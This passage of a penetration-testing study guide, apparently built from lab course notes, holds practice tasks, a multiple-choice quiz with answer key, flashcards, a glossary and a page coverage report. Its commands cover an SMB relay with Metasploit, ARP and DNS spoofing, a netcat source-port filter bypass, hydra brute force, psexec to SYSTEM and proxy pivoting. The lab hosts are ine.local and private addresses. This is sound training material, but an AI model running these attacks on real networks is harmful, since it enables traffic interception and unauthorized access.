Then: `grep -i "user\|share" snmpinfo`

Expect: `snmp-win32-users` with five accounts.

Answer: list the accounts and the Windows build.

**Task 15. Configure the relay.**

Scenario: the target has signing off.

Do: set the three addresses and start the listener.

Command:

```bash
use exploit/windows/smb/smb_relay
set SRVHOST 172.16.5.101
set LHOST 172.16.5.101
set SMBHOST 172.16.5.10
exploit
```

Expect: `Started service listener on 172.16.5.101:445`.

Answer: explain the job of each of the three options.

**Task 16. Poison the path.**

Scenario: the relay listener is running.

Do: enable forwarding, fake DNS, and poison both directions.

Command: `echo 1 > /proc/sys/net/ipv4/ip_forward`

Then: `echo "172.16.5.101 *.sportsfoo.com" > dns`

Then: `dnsspoof -i eth1 -f dns`

Then, in two terminals:

```bash
arpspoof -i eth1 -t 172.16.5.5 172.16.5.1
arpspoof -i eth1 -t 172.16.5.1 172.16.5.5
```

Expect: `arp reply` lines in both terminals.

Answer: explain what breaks if forwarding is off.

**Task 17. Flag 1 from the diagnostic port.**

Scenario: `target1.ine.local` has port 13337 open.

Do: connect from source port 53.

Command: `sudo nc -p 53 target1.ine.local 13337`

Expect: the NETDIAG banner and a token.

Answer: give the token and the SNMP hint in the banner.

**Task 18. The full chain.**

Scenario: you have Flag1 and the SNMP hint.

Do: walk SNMP, read the public share, use `svc_backup`, then reach
target2.

Command: `snmpwalk -v1 -c mngt target1.ine.local .1 > snmp`

Then: `grep -iE "flag|account" snmp`

Then: `smbclient //target1.ine.local/public -N`

Then: `smbclient //target1.ine.local/backup -U svc_backup`

Then: `ssh svc_backup@target1.ine.local`

Then: `smbclient //192.131.54.3/dropbox -N`

Then: `smbclient //192.131.54.3/sql-backups -U db_admin`

Expect: Flags 2 to 6, one per step.

Answer: list all six flags in order with the step that produced each.

### Exam-style questions

**Question 1.** Which Nmap option skips host discovery and treats every
target as up?

- A. `-sn`
- B. `-Pn`
- C. `-sA`
- D. `-F`

**Question 2.** An ACK scan reports `445/tcp unfiltered`. What does that
mean?

- A. The port is open and accepting connections.
- B. The port is closed.
- C. A firewall did not block the packet.
- D. The service is SMB1.

**Question 3.** Which ports belong to NetBIOS?

- A. 137 UDP, 138 UDP, 139 TCP
- B. 139 TCP, 445 TCP, 3389 TCP
- C. 161 UDP, 162 UDP, 445 TCP
- D. 135 TCP, 137 TCP, 139 TCP

**Question 4.** Which Nmap script reports whether SMB message signing is
enabled?

- A. `smb-protocols`
- B. `smb-enum-users`
- C. `smb-security-mode`
- D. `smb-os-discovery`

**Question 5.** Which RID belongs to the built-in Administrator account?

- A. 501
- B. 1000
- C. 500
- D. 1009

**Question 6.** Which tool turns a local admin SMB credential into a
SYSTEM shell?

- A. Hydra
- B. psexec.py
- C. smbclient
- D. snmpwalk

**Question 7.** Why must Nmap use `-sT` when it runs through proxychains?

- A. `-sS` needs root.
- B. A SOCKS proxy forwards full TCP connections, not raw packets.
- C. `-sT` is faster.
- D. `-sS` cannot scan one port.

**Question 8.** In the `smb_relay` module, which option names the host
that receives the relayed authentication?

- A. `SRVHOST`
- B. `LHOST`
- C. `SMBHOST`
- D. `RHOSTS`

**Question 9.** Which UDP port does SNMP use for queries?

- A. 161
- B. 162
- C. 137
- D. 445

**Question 10.** Which netcat option sets the source port for a
connection?

- A. `-s`
- B. `-p`
- C. `-l`
- D. `-v`

### Answer key

**1. B.** `-Pn` skips discovery. `-sn` is discovery only, `-sA` is an ACK
scan, and `-F` is a fast port list.

**2. C.** `unfiltered` means the ACK was not dropped. It says nothing
about a listener. Use `-sS` or `-sT` to prove the port is open.

**3. A.** Name service on 137 UDP, datagram service on 138 UDP, session
service on 139 TCP. 445 is SMB without NetBIOS.

**4. C.** `smb-security-mode` prints `message_signing`. `smb-protocols`
prints dialects, and `smb-enum-users` prints accounts.

**5. C.** RID 500 is Administrator. 501 is Guest, and 1000 and above are
normal accounts.

**6. B.** `psexec.py` uploads a service binary to `ADMIN$` and starts it,
which runs as SYSTEM.

**7. B.** A SOCKS proxy carries a completed TCP connection. A half-open
SYN scan needs raw packets, so it cannot pass through.

**8. C.** `SMBHOST` is the relay target. `SRVHOST` is the listener and
`LHOST` is the payload callback.

**9. A.** UDP 161 for queries, UDP 162 for traps.

**10. B.** `-p` sets the source port in netcat. `-s` is not a netcat
source-port option, `-l` listens, and `-v` is verbose.

## 7. Recap Card and Flashcards

### Recap Card

One line per command, with the block that explains it.

- `nmap -sn 10.4.27.0/24` finds live hosts. 3.3
- `nmap -Pn -sS -F <host>` fast SYN scan. 3.3
- `nmap -Pn -sA -p445,3389 <host>` maps the firewall. 3.3
- `nmap -f --mtu 8 -D <decoys> -g 53` evades filters. 3.4
- `nmap -p445 --script smb-protocols <host>` lists dialects. 3.6
- `nmap -p445 --script smb-security-mode <host>` reads signing. 3.6
- `nmap -p445 --script smb-enum-users.nse <host>` lists accounts. 3.7
- `hydra -L users.txt -P unix_passwords.txt <host> smb` guesses. 3.7
- `psexec.py administrator@<host>` gives SYSTEM. 3.7
- `run autoroute -s 10.4.26.0/20` adds a route. 3.8
- `use auxiliary/server/socks_proxy` starts a proxy. 3.8
- `proxychains nmap <host> -sT -Pn -p 445` scans through it. 3.8
- `net use D: \\<host>\Documents` maps a share. 3.9
- `dir D:` and `type D:\FLAG2.txt` read it. 3.9
- `smbclient -L //<host> -N` tests a null session. 3.10
- `cat /etc/proxychains4.conf` shows the proxy line. 3.11
- `jobs` lists background modules. 3.11
- `migrate -N explorer.exe` switches to the user token. 3.12
- `snmpget -v1 -c public <host> <OID>` reads one value. 3.13
- `snmpwalk -v1 -c public <host>` walks the tree. 3.14
- `nmap -sU -p161 --script snmp-* <host> > snmpinfo` saves it. 3.14
- `set SRVHOST`, `set LHOST`, `set SMBHOST` configures relay. 3.16
- `echo 1 > /proc/sys/net/ipv4/ip_forward` enables routing. 3.17
- `dnsspoof -i eth1 -f dns` fakes DNS. 3.17
- `arpspoof -i eth1 -t <victim> <gateway>` poisons ARP. 3.17
- `sudo nc -p 53 <host> 13337` reads the diagnostic port. 3.19
- `snmpwalk -v1 -c mngt <host> .1 > snmp` walks with the string. 3.20
- `snmpget -v2c -c mngt <host> <OID>` reads the flag. 3.20
- `smbclient //<host>/public -N` reads the open share. 3.21
- `smbclient //<host>/backup -U svc_backup` reads the locked one. 3.22
- `getent hosts target2.ine.local` resolves the name. 3.23
- `ssh -L 4450:192.131.54.3:445 svc_backup@target1` tunnels. 3.23
- `smbclient //192.131.54.3/sql-backups -U db_admin` reads the last. 3.24

### Flashcards

1. Q: What is a packet? A: A header plus a payload that carries one piece
   of a message.
2. Q: Which OSI layer does ARP spoofing attack? A: Layer 2.
3. Q: What does `-sn` do? A: Host discovery only, no port scan.
4. Q: What does `-Pn` do? A: Skips discovery and treats the host as up.
5. Q: What does `unfiltered` mean? A: A firewall did not block the packet.
6. Q: What does `-F` scan? A: The 100 most common ports.
7. Q: What does `-f` do? A: Splits packets into 8-byte fragments.
8. Q: What does `-D` do? A: Sends the probe from decoy addresses.
9. Q: What does `-g 53` do? A: Sets the source port to 53.
10. Q: Which ports does NetBIOS use? A: 137 UDP, 138 UDP, 139 TCP.
11. Q: Which port does SMB use directly? A: TCP 445.
12. Q: What is SMB1's risk? A: Known remote code execution flaws.
13. Q: Which script lists SMB dialects? A: `smb-protocols`.
14. Q: Which script reports signing? A: `smb-security-mode`.
15. Q: Which field blocks a relay? A: `message_signing: enabled`.
16. Q: Which RID is Administrator? A: 500.
17. Q: Which RID is Guest? A: 501.
18. Q: Why does Hydra use one SMB task? A: SMB dislikes parallel logins.
19. Q: What does psexec upload? A: A service binary to `ADMIN$`.
20. Q: What privilege does psexec give? A: `NT AUTHORITY\SYSTEM`.
21. Q: What does autoroute do? A: Adds a route through a session.
22. Q: What does socks_proxy do? A: Forwards TCP through the session.
23. Q: Why `-sT` through proxychains? A: SOCKS carries full connections.
24. Q: Where does an `ssh -L` listener bind? A: On the SSH client.
25. Q: Why does `net view` fail as SYSTEM? A: The machine account has no
    remote rights.
26. Q: How do you fix it? A: Migrate to `explorer.exe`.
27. Q: What is a null session? A: An SMB logon with no username or
    password.
28. Q: Which flag tests it in smbclient? A: `-N`.
29. Q: Which port does SNMP query? A: UDP 161.
30. Q: Which port do SNMP traps use? A: UDP 162.
31. Q: What is a community string? A: The plain text SNMP password.
32. Q: What are the three common strings? A: `public`, `private`,
    `secret`.
33. Q: What is an OID? A: A dotted number that names one value in the MIB.
34. Q: What does an SMB relay need? A: Captured NTLM, signing off, a
    second host.
35. Q: Which option is the relay target? A: `SMBHOST`.
36. Q: What does dnsspoof do? A: Answers DNS queries with fake records.
37. Q: What does arpspoof do? A: Claims an IP is at the attacker's MAC.
38. Q: Why enable IP forwarding? A: So the victim's traffic still passes.
39. Q: Which netcat option sets the source port? A: `-p`.
40. Q: What does `getent hosts` do? A: Resolves a name using the local
    NSS config.

## 8. Glossary

**ACK scan.** A scan that sends an ACK packet to map firewall rules. It
reports filtered or unfiltered, not open.

**ARP spoofing.** Sending fake ARP replies so a host maps an IP address to
the attacker's MAC address.

**Autoroute.** A Metasploit feature that adds a network route through an
existing session.

**Community string.** The plain text password used by SNMPv1 and SNMPv2c.

**CIFS.** Common Internet File System, an older name for SMB.

**Decoy.** A fake source address used to hide the real scanner.

**DNS spoofing.** Answering a DNS query with a forged record so the victim
connects to the attacker.

**Fragment.** A piece of an IP packet that was split because it exceeded
the link MTU.

**Guest account.** A built-in Windows account with no password by default.
Disabled on modern systems.

**IPC$.** The SMB share that carries inter-process communication and RPC.
It is not a file share.

**LHOST.** In Metasploit, the address the payload connects back to.

**MIB.** Management Information Base. The tree of values an SNMP agent
exposes.

**MITM.** Man in the middle. An attacker who sits between two hosts and
can read or change their traffic.

**MTU.** Maximum Transmission Unit. The largest packet a link carries.

**NetBIOS.** An old Windows API and protocol suite for name resolution and
local communication, on 137, 138, and 139.

**NSE.** Nmap Scripting Engine. The Lua engine behind `--script`.

**Null session.** An SMB connection with an empty username and password.

**NTLM.** NT LAN Manager. The challenge-response authentication Windows
uses when Kerberos is not available.

**OID.** Object identifier. A dotted number that names one value in a MIB.

**Pass-the-hash.** Using a captured NTLM hash directly, without cracking
it.

**Pivot.** Using a compromised host to reach another network.

**Proxychains.** A tool that redirects a program's TCP connections through
a proxy.

**PsExec.** A remote execution technique that uploads a service binary and
starts it, giving SYSTEM.

**RID.** Relative identifier. The number that identifies a Windows
account.

**Samba.** The Linux implementation of SMB.

**SMB.** Server Message Block. The Windows file and printer sharing
protocol on TCP 445.

**SMB relay.** Forwarding a captured NTLM authentication to another server
to log in as the victim.

**SMB signing.** A cryptographic signature on SMB traffic that proves the
sender. It blocks relay attacks.

**SNMP.** Simple Network Management Protocol. A UDP protocol for reading
and setting device values.

**SNMP trap.** An unsolicited alert sent from an agent to a manager on UDP
162.

**SOCKS proxy.** A proxy that forwards any TCP connection, regardless of
protocol.

**Source port filter.** An access rule that checks the client's source
port instead of authenticating the client.

**SRVHOST.** In Metasploit, the address a server module listens on.

**SYN scan.** A half-open TCP scan that sends SYN and reads the reply
without completing the handshake.

**Tunnel.** An encapsulated connection that carries another protocol
through it. SSH `-L` is a port tunnel.

**UNC path.** A Windows path in the form `\\host\share`.

**Unfiltered.** A scan result meaning the packet was not blocked. It does
not mean open.

**Workgroup.** A peer-to-peer Windows network name, such as `ASHCROFT` or
`ATTACKDEFENSE`.

## 9. Coverage Report

### Page map

| Page | Content | Block |
|------|---------|-------|
| 1 | Course topics and learning objectives | Section 1 |
| 2 | Network protocols and packets | 3.1 |
| 3 | OSI model and the seven layers | 3.2 |
| 4 | nmap -sn, -sS -F, -sA, Wireshark | 3.3 |
| 5 | Fragmentation, MTU, decoys | 3.4 |
| 6 | NetBIOS services and ports | 3.5 |
| 7 | SMB versions and ports | 3.5 |
| 8 | nmap demo.ine.local, nbtscan | 3.6 |
| 9 | hosts file, nmblookup, nbstat, dialects | 3.6 |
| 10 | smb-security-mode, smbclient -L | 3.6 |
| 11 | smb-enum-users, hydra, psexec | 3.7 |
| 12 | autoroute, search socks, socks_proxy | 3.8 |
| 13 | proxychains nmap, migrate, net view | 3.8 |
| 14 | net use D: and K:, dir D: | 3.9 |
| 15 | Second run, guest, null session | 3.10 |
| 16 | Pivot steps 14-15, proxychains config | 3.11 |
| 17 | proxychains4.conf, socks_proxy options | 3.11 |
| 18 | set SRVPORT and VERSION, exploit, jobs | 3.11 |
| 19 | sessions -i, net view access denied | 3.12 |
| 20 | migrate, net view works, net use | 3.12 |
| 21 | net use, dir D: | 3.12 |
| 22 | SNMP components, versions, ports | 3.13 |
| 23 | SNMP enumeration objectives | 3.13 |
| 24 | nmap -sU 161, scripts, snmp-brute | 3.14 |
| 25 | snmp-* output, snmpwalk | 3.14 |
| 26 | SMB relay theory | 3.15 |
| 27 | smb_relay options, network diagram | 3.16 |
| 28 | dnsspoof, ip_forward, arpspoof, exploit | 3.17 |
| 29 | dnsspoof steps, arpspoof, Lab10 note | 3.17 |
| 30 | CTF 1 and the six tasks | 3.18 |
| 31 | nmap -A, nc -p 53, Flag1, snmpwalk | 3.19, 3.20 |
| 32 | snmpwalk, grep, snmpget Flag2, smb_login | 3.20, 3.21 |
| 33 | public Flag3, backup Flag4, SSH | 3.21, 3.22 |
| 34 | hosts, getent, ssh -L, dropbox Flag5 | 3.23 |
| 35 | sql-backups Flag6 | 3.24 |

### [UNCLEAR] items

1. Page 4, 5, 9, 25: several captures end mid-command. The source marks
   them `[screenshot ends here]`. No results were invented.
2. Page 9: the top of `/etc/hosts` is scrolled off. Only the visible lines
   are reproduced.
3. Page 12: the `search socks` Description column is clipped. The module
   names are complete.
4. Page 15: the guest and null session explanation is cut at `and soon.`
   The meaning is clear from the context.
5. Page 25: the start of the `snmp-*` output is scrolled off. The visible
   block begins at `Status: up`.
6. Page 27: the options table Description column is clipped. The option
   names and values are complete.
7. Page 28: the dnsspoof file line is clipped at `*.sportsfoo`. The
   `.com` suffix is restored from page 29, which prints the same command
   in full.
8. Page 31: the ED25519 host key fingerprint is not legible at any scale.
   The ECDSA fingerprint is pixel-verified.
9. Page 34: the README password line has a wide gap after `Sql!`. It is
   read as `Sql! Backup2024`, with a space.

### Items to double check

1. The password `Sql! Backup2024`. The space may be a typesetting gap. It
   is the value the notes read, and it is the value used in the walkthrough.
2. `/etc/hosts` on target1 lists `target1.ine.local` twice, with
   192.85.138.3 and 192.131.54.2. The duplicate is reproduced as printed.
3. The course slide prints "Exploitation & Exploitation" on page 1. It is
   a typo for "Exploitation & Post-Exploitation".
4. The `nbtscan` scans on 10.4.30.0/24 and /20 return no rows in the
   notes. The guide does not invent hosts.
5. The content of `FLAG2.txt` is not shown in the notes, only the file
   listing. The guide shows how to read it, not the value.
6. The `smb_login` output does not print the password it found. The manual
   path in 3.22 uses `svc_backup` and the password from the brute force.
7. Page 21 ends after `dir D:` without the `dir K:` output. The guide
   covers `dir D:` only.
8. The `snmpwalk` command on page 24 is cut at `demo.ine.loc`. The full
   host name is `demo.ine.local`.
9. The `ls -la /etc/snmp/` listing does not show `.flag2`, but the SNMP
   value names `/etc/snmp/.flag2`. The two captures do not agree.

### Coverage confirmation

- All 35 pages are mapped to a block or a section.
- Every tool, port, path, account, and flag from the notes appears in the
  guide with its exact value.
- Every command is explained next to its theory, with output and a reading
  guide.
- No separate Commands, Tools, or Cheat Sheet section exists. The only
  command list is the Recap Card in section 7.
- The guide is written for authorized labs and legal practice only.
